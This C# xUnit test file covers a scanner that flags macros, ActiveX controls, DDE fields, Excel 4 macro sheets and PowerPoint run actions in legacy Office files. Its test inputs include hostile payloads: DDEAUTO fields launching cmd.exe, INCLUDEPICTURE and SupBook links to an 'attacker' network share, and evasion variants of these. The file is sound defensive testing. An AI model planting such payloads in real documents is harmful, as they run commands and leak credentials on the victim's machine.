using System.Buffers.Binary;
using DocuTrust.Core.Models;
using DocuTrust.Core.Services;
using DocuTrust.Tests.TestSupport;
using Xunit;

namespace DocuTrust.Tests;

/// <summary>
/// DT-058: macros, links and controls in .doc, .xls and .ppt files are found by the structure of the file. Searching
/// the bytes for a few names missed everything that is stored under another name or compressed.
/// </summary>
public class LegacyStructureTests
{
    private const ushort Bof = 0x0809;
    private const ushort Eof = 0x000A;
    private const ushort BoundSheet = 0x0085;
    private const ushort FilePass = 0x002F;
    private const ushort SupBook = 0x01AE;
    private const ushort ExternSheet = 0x0017;
    private const ushort Biff8 = 0x0600;
    private const ushort Biff5 = 0x0500;
    private const ushort Globals = 0x0005;
    private const ushort Worksheet = 0x0010;
    private const ushort MacroSheet = 0x0040;
    private const ushort VbaModule = 0x0006;

    private static Task<DocuTrustFileCheckResult> Scan(CfbBuilder file, string name) => Scan(file.Build(), name);

    private static Task<DocuTrustFileCheckResult> Scan(byte[] content, string name)
        => new DocuTrustOfficeScanner().ScanFileContentAsync(TestFiles.FormFile(content, name));

    // ---- Any legacy file ----

    [Theory]
    [InlineData("Macros")]
    [InlineData("macros")]
    [InlineData("VBA")]
    [InlineData("_VBA_PROJECT")]
    public async Task LegacyScan_MacroStorage_IsRefused(string storage)
    {
        var result = await Scan(CfbBuilder.Word().Storage(storage), "a.doc");

        Assert.False(result.IsClean);
        Assert.Contains("VBA", result.Message);
    }

    [Fact]
    public async Task LegacyScan_ActiveXControlStream_IsRefused()
    {
        var result = await Scan(CfbBuilder.Word().Stream("\u0003OCXNAME", TestFiles.Utf16("Button1")), "a.doc");

        Assert.False(result.IsClean);
        Assert.Contains("ActiveX", result.Message);
    }

    [Theory]
    [InlineData("Shell Company annual report")]
    [InlineData("Execute the plan")]
    public async Task LegacyScan_OrdinaryWordsThatAreAlsoCommands_AreClean(string text)
    {
        var result = await Scan(CfbBuilder.Word(TestFiles.Ascii(text)), "a.doc");

        Assert.True(result.IsClean, result.Message);
    }

    [Fact]
    public async Task LegacyScan_CompoundFileThatIsNotADocument_IsRefused()
    {
        var installer = new CfbBuilder().Stream("\u4840\u3F3F\u4577", new byte[5000]).Stream("Data1.cab", new byte[5000]);

        var result = await Scan(installer, "setup.doc");

        Assert.False(result.IsClean);
        Assert.Contains("not a recognised", result.Message);
    }

    [Fact]
    public async Task LegacyScan_UnreadableStructure_IsRefused()
    {
        var result = await Scan(TestFiles.Cfb(8192), "a.doc");

        Assert.False(result.IsClean);
        Assert.Contains("cannot be read", result.Message);
    }

    [Fact]
    public async Task LegacyScan_NonSeekableStream_IsNotReportedAsScanned()
    {
        var content = CfbBuilder.Word().Build();
        var file = new StreamFormFile(() => new TrickleStream(content, seekable: false), content.Length, "a.doc");

        var result = await new DocuTrustOfficeScanner().ScanFileContentAsync(file);

        Assert.False(result.IsClean);
        Assert.False(result.IsScanned);
    }

    // The format allows one value for each. A reader that trusts another one would look for the streams elsewhere.
    [Theory]
    [InlineData(26, 4)]  // version 4 has larger sectors
    [InlineData(56, 64)] // size from which a stream is stored in ordinary sectors
    public async Task LegacyScan_HeaderThatReadersInterpretDifferently_IsRefused(int offset, ushort value)
    {
        var file = CfbBuilder.Word().Build();
        BinaryPrimitives.WriteUInt16LittleEndian(file.AsSpan(offset), value);

        var result = await Scan(file, "a.doc");

        Assert.False(result.IsClean);
    }

    // ---- Word ----

    [Theory]
    [InlineData("\u0013DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\" \u0014x\u0015")]
    [InlineData("\u0013 DDE Excel \"[book]\" \u0015")]
    [InlineData("\u0013 INCLUDEPICTURE \"\\\\\\\\attacker\\\\share\\\\x.png\" \u0014\u0015")]
    public async Task WordScan_DangerousField_IsRefusedInBothTextEncodings(string field)
    {
        var narrow = await Scan(CfbBuilder.Word(TestFiles.Ascii(field)), "a.doc");
        var wide = await Scan(CfbBuilder.Word(TestFiles.Utf16(field)), "a.doc");

        Assert.False(narrow.IsClean);
        Assert.False(wide.IsClean);
    }

    [Theory]
    [InlineData(64 * 1024 - 40)] // the field name straddles the edge of the first read window
    [InlineData(200_000)]
    public async Task WordScan_DangerousFieldFarIntoTheStream_IsRefused(int offset)
    {
        var text = new byte[offset + 100];
        TestFiles.Ascii("\u0013DDEAUTO cmd.exe \u0015").CopyTo(text, offset);

        var result = await Scan(CfbBuilder.Word(text), "a.doc");

        Assert.False(result.IsClean);
    }

    private const string NetworkPicture = "\"\\\\\\\\attacker\\\\share\\\\x.png\"";

    public static TheoryData<string, string> UnusualWordFields => new()
    {
        { "tab in front of the name", "\u0013\tDDEAUTO service topic\u0015" },
        { "quotes in front of the name", "\u0013\"' DDEAUTO service topic\u0015" },
        { "tab after the name", "\u0013DDEAUTO\tservice topic\u0015" },
        { "line break after the name", "\u0013DDEAUTO\vservice topic\u0015" },
        { "many spaces in front of the name", "\u0013" + new string(' ', 400) + "DDEAUTO service topic\u0015" },
        { "more spaces than are read", "\u0013" + new string(' ', 5000) + "DDEAUTO service topic\u0015" },
        { "target further away than is read", "\u0013INCLUDEPICTURE " + new string(' ', 5000) + NetworkPicture + "\u0015" },
        { "name computed by another field", "\u0013 \u0013 QUOTE \"DDE\" \u0014DDE\u0015 service topic \u0014x\u0015" },
        { "target after a nested field", "\u0013INCLUDEPICTURE \\c \u0013 PAGE \u00141\u0015 " + NetworkPicture + "\u0014\u0015" },
        { "network path in a later argument", "\u0013INCLUDEPICTURE \"x.png\" " + NetworkPicture + "\u0014\u0015" },
    };

    [Theory]
    [MemberData(nameof(UnusualWordFields))]
    public async Task WordScan_DangerousFieldInAnUnusualForm_IsRefused(string form, string field)
    {
        var narrow = await Scan(CfbBuilder.Word(TestFiles.Ascii(field)), "a.doc");
        var wide = await Scan(CfbBuilder.Word(TestFiles.Utf16(field)), "a.doc");

        Assert.False(narrow.IsClean, form);
        Assert.False(wide.IsClean, form);
    }

    [Fact]
    public async Task WordScan_ZeroInFrontOfTheTarget_IsRefused()
    {
        var result = await Scan(CfbBuilder.Word(TestFiles.Ascii("\u0013INCLUDEPICTURE \0" + NetworkPicture + "\u0015")), "a.doc");

        Assert.False(result.IsClean);
    }

    [Theory]
    [InlineData("\u0013 IF \u0013 PAGE \u00141\u0015 = 1 \"first\" \"other\" \u0014first\u0015")]
    [InlineData("\u0013 HYPERLINK \"https://example.com/\" \\o \"\u0013 TITLE \u0014t\u0015\" \u0014x\u0015")]
    [InlineData("\u0013\u0013\u0013\u0014\u0015")]                 // field marks as they occur in binary data
    [InlineData("\u0013\u0013AB\u0002\u0007 \u0015")]
    [InlineData("\u0013\u0013A b\u0015")]
    public async Task WordScan_NestedFieldsAndStrayMarks_AreClean(string text)
    {
        var narrow = await Scan(CfbBuilder.Word(TestFiles.Ascii(text)), "a.doc");
        var wide = await Scan(CfbBuilder.Word(TestFiles.Utf16(text)), "a.doc");

        Assert.True(narrow.IsClean, narrow.Message);
        Assert.True(wide.IsClean, wide.Message);
    }

    [Fact]
    public async Task WordScan_OrdinaryFields_AreClean()
    {
        var text = TestFiles.Ascii("\u0013 PAGE \u00141\u0015 \u0013 HYPERLINK \"https://example.com/\" \u0014site\u0015 \u0013 TOC \\o \"1-3\" \u0014\u0015");

        var result = await Scan(CfbBuilder.Word(text), "a.doc");

        Assert.True(result.IsClean, result.Message);
    }

    // ---- Excel ----

    [Fact]
    public async Task ExcelScan_OrdinaryWorkbook_IsClean()
    {
        var result = await Scan(Workbook(new Records().Sheet(sheetType: 0, substream: Worksheet)), "a.xls");

        Assert.True(result.IsClean, result.Message);
    }

    [Theory]
    [InlineData(1, MacroSheet)] // declared in the sheet list and in the sheet
    [InlineData(1, Worksheet)]  // declared in the sheet list only
    [InlineData(0, MacroSheet)] // declared in the sheet only
    public async Task ExcelScan_Excel4MacroSheet_IsRefused(byte sheetType, ushort substream)
    {
        var result = await Scan(Workbook(new Records().Sheet(sheetType, substream)), "a.xls");

        Assert.False(result.IsClean);
        Assert.Contains("XLM", result.Message);
    }

    [Theory]
    [InlineData(6, VbaModule)]
    [InlineData(0, VbaModule)]
    public async Task ExcelScan_VbaModuleSheet_IsRefused(byte sheetType, ushort substream)
    {
        var result = await Scan(Workbook(new Records().Sheet(sheetType, substream)), "a.xls");

        Assert.False(result.IsClean);
        Assert.Contains("VBA", result.Message);
    }

    [Fact]
    public async Task ExcelScan_EncryptionRecordBehindManyOthers_IsReportedAsEncrypted()
    {
        var records = new Records();
        for (int i = 0; i < 2000; i++)
            records.Add(0x0042, new byte[2]);
        records.Add(FilePass, new byte[6]);

        var result = await Scan(Workbook(records), "a.xls");

        Assert.False(result.IsClean);
        Assert.True(result.IsEncrypted);
    }

    [Theory]
    [InlineData("cmd\u0003/c calc", "DDE")]
    [InlineData("\u0001\u0001@attacker\u0003share\u0003book.xls", "network path")]
    [InlineData("\\\\attacker\\share\\book.xls", "network path")]
    [InlineData("\u0001\u0005&\\\\attacker\\share\\finance\\2026\\book.xls", "network path")] // "&" is the length, 38
    public async Task ExcelScan_DangerousExternalReference_IsRefused(string path, string expected)
    {
        var narrow = await Scan(Workbook(new Records().Add(SupBook, SupBookBody(path, wide: false))), "a.xls");
        var wide = await Scan(Workbook(new Records().Add(SupBook, SupBookBody(path, wide: true))), "a.xls");

        Assert.False(narrow.IsClean);
        Assert.Contains(expected, narrow.Message);
        Assert.False(wide.IsClean);
        Assert.Contains(expected, wide.Message);
    }

    [Fact]
    public async Task ExcelScan_DdeLinkInExcel95Workbook_IsRefused()
    {
        byte[] name = [.. "\x0A"u8, .. TestFiles.Ascii("cmd\u0003/c calc")];

        var result = await Scan(Workbook(new Records(Biff5).Add(ExternSheet, name)), "a.xls");

        Assert.False(result.IsClean);
        Assert.Contains("DDE", result.Message);
    }

    [Fact]
    public async Task ExcelScan_ReferenceToALocalWorkbook_IsClean()
    {
        var records = new Records().Add(SupBook, SupBookBody("\u0001budget.xls", wide: false)).Add(SupBook, [1, 0, 1, 4]);

        var result = await Scan(Workbook(records), "a.xls");

        Assert.True(result.IsClean, result.Message);
    }

    [Fact]
    public async Task ExcelScan_WorkbookWithoutAnEnd_IsRefused()
    {
        var truncated = new Records().Add(0x0042, new byte[2]).Bytes;

        var result = await Scan(new CfbBuilder().Stream("Workbook", truncated), "a.xls");

        Assert.False(result.IsClean);
        Assert.Contains("cannot be read", result.Message);
    }

    // ---- PowerPoint ----

    [Fact]
    public async Task PowerPointScan_OrdinaryPresentation_IsClean()
    {
        var records = PptRecord(0x000F, 0x03E8, PptRecord(0, 0x0FA8, TestFiles.Ascii("Shell slide")));

        var result = await Scan(Presentation(records), "a.ppt");

        Assert.True(result.IsClean, result.Message);
    }

    [Fact]
    public async Task PowerPointScan_VbaProjectRecord_IsRefused()
    {
        var records = PptRecord(0x000F, 0x03E8, PptRecord(0x001F, 0x03FF, PptRecord(2, 0x0400, new byte[12])));

        var result = await Scan(Presentation(records), "a.ppt");

        Assert.False(result.IsClean);
        Assert.Contains("VBA", result.Message);
    }

    [Theory]
    [InlineData(1)] // runs a macro
    [InlineData(2)] // runs a program
    public async Task PowerPointScan_ClickThatRunsSomething_IsRefused(byte action)
    {
        var atom = new byte[16];
        atom[8] = action;

        var result = await Scan(Presentation(PptRecord(0, 0x0FF3, atom)), "a.ppt");

        Assert.False(result.IsClean);
        Assert.Contains("action", result.Message);
    }

    [Fact]
    public async Task PowerPointScan_ClickThatOpensALink_IsClean()
    {
        var atom = new byte[16];
        atom[8] = 4;

        var result = await Scan(Presentation(PptRecord(0, 0x0FF3, atom)), "a.ppt");

        Assert.True(result.IsClean, result.Message);
    }

    [Fact]
    public async Task PowerPointScan_ActiveXControlRecord_IsRefused()
    {
        var result = await Scan(Presentation(PptRecord(0x000F, 0x0FEE, new byte[8])), "a.ppt");

        Assert.False(result.IsClean);
        Assert.Contains("ActiveX", result.Message);
    }

    [Theory]
    [InlineData(0)]
    [InlineData(64 * 1024 - 12)] // the record header straddles the edge of the first read window
    public async Task PowerPointScan_CompressedObjectWithMacros_IsRefused(int offset)
    {
        var macroDocument = CfbBuilder.Word().Storage("VBA").Build();
        byte[] content = [.. BitConverter.GetBytes(macroDocument.Length), .. Zlib(macroDocument)];

        var result = await Scan(Presentation([.. new byte[offset], .. PptRecord(0x0010, 0x1011, content)]), "a.ppt");

        Assert.False(result.IsClean);
        Assert.Contains("VBA", result.Message);
    }

    [Fact]
    public async Task PowerPointScan_UncompressedObjectWithMacros_IsRefused()
    {
        var macroDocument = CfbBuilder.Word().Storage("VBA").Build();

        var result = await Scan(Presentation(PptRecord(0, 0x1011, macroDocument)), "a.ppt");

        Assert.False(result.IsClean);
        Assert.Contains("VBA", result.Message);
    }

    [Fact]
    public async Task PowerPointScan_BytesThatOnlyLookLikeAnObject_AreClean()
    {
        var result = await Scan(Presentation(PptRecord(0x0010, 0x1011, TestFiles.Ascii("not compressed data at all"))), "a.ppt");

        Assert.True(result.IsClean, result.Message);
    }

    // ---- Builders ----

    private static CfbBuilder Workbook(Records globals) => new CfbBuilder().Stream("Workbook", globals.Build());

    private static CfbBuilder Presentation(byte[] records) => new CfbBuilder().Stream("PowerPoint Document", records);

    private static byte[] PptRecord(ushort versionAndInstance, ushort type, byte[] content)
        => [.. BitConverter.GetBytes(versionAndInstance), .. BitConverter.GetBytes(type), .. BitConverter.GetBytes(content.Length), .. content];

    private static byte[] SupBookBody(string path, bool wide)
        => [1, 0, (byte)path.Length, 0, (byte)(wide ? 1 : 0), .. wide ? TestFiles.Utf16(path) : TestFiles.Ascii(path)];

    private static byte[] Zlib(byte[] data)
    {
        using var output = new MemoryStream();
        using (var zlib = new System.IO.Compression.ZLibStream(output, System.IO.Compression.CompressionLevel.Optimal))
            zlib.Write(data);
        return output.ToArray();
    }

    /// <summary>The records of a workbook: the global ones, then one substream for each sheet.</summary>
    private sealed class Records
    {
        private readonly ushort _version;
        private readonly MemoryStream _globals = new();
        private readonly List<(long OffsetField, ushort Substream)> _sheets = new();

        public Records(ushort version = Biff8)
        {
            _version = version;
            AddBof(_globals, Globals);
        }

        public byte[] Bytes => _globals.ToArray();

        public Records Add(ushort type, byte[] body)
        {
            Write(_globals, type, body);
            return this;
        }

        public Records Sheet(byte sheetType, ushort substream)
        {
            _sheets.Add((_globals.Position + 4, substream));
            return Add(BoundSheet, [0, 0, 0, 0, 0, sheetType, 1, 0, (byte)'S']);
        }

        public byte[] Build()
        {
            Write(_globals, Eof, []);
            foreach (var (offsetField, substream) in _sheets)
            {
                uint start = (uint)_globals.Position;
                AddBof(_globals, substream);
                Write(_globals, Eof, []);
                BinaryPrimitives.WriteUInt32LittleEndian(_globals.GetBuffer().AsSpan((int)offsetField), start);
            }
            return Bytes;
        }

        private void AddBof(MemoryStream output, ushort substream)
            => Write(output, Bof, [.. BitConverter.GetBytes(_version), .. BitConverter.GetBytes(substream), .. new byte[12]]);

        private static void Write(MemoryStream output, ushort type, byte[] body)
        {
            output.Write(BitConverter.GetBytes(type));
            output.Write(BitConverter.GetBytes((ushort)body.Length));
            output.Write(body);
        }
    }
}
